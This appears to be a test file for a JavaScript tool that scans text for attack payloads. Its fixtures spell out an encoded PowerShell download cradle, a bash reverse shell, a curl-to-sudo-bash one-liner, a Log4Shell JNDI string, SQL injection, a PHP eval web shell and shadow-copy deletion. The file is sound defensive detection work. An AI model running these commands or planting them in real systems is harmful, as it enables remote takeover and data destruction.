// Run with: node tests/payload.test.js
require("../docs/js/payload.js");
const P = globalThis.KPayload, assert = require("assert");
const utf16b64 = s => Buffer.from(s, "utf16le").toString("base64");
const t = (name, input, want, notWant) => {
  const r = P.analyze(input), ids = r.findings.map(f => f.id);
  (want || []).forEach(w => assert(ids.includes(w), name + ": expected " + w + " got " + ids.join(",")));
  (notWant || []).forEach(w => assert(!ids.includes(w), name + ": did not expect " + w));
  console.log("ok", name, "->", r.verdict, ids.join(","));
};
t("encoded powershell", "powershell.exe -NoP -W Hidden -enc " + utf16b64("IEX (New-Object Net.WebClient).DownloadString('http://1.2.3.4/a.ps1')"), ["ps_enc", "ps_cradle", "ps_hidden"]);
t("reverse shell", "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1", ["revshell"]);
t("curl pipe sh", "curl -s http://evil.example/x.sh | sudo bash", ["pipesh"]);
t("log4shell", "GET /?x=${jndi:ldap://attacker.example/a}", ["log4shell"]);
t("sqli", "id=1' OR 1=1 -- ", ["sqli"]);
t("webshell", "<?php eval($_POST['x']); ?>", ["webshell"]);
t("nested base64 of cradle", Buffer.from("iex (iwr http://evil.example/p.ps1)").toString("base64"), ["ps_cradle"]);
t("ransomware prep", "vssadmin delete shadows /all /quiet", ["impact"]);
t("clean text", "Hello, this is the quarterly report. Revenue grew 4 percent.", [], ["ps_enc", "revshell", "sqli", "xss"]);
const clean = P.analyze("Hello world");
assert.strictEqual(clean.verdict, "No known signs"); assert(/does not prove/.test(clean.note));
assert.strictEqual(P.analyze("").verdict, "Nothing to check");
console.log("all payload tests passed, rules:", P.RULES);
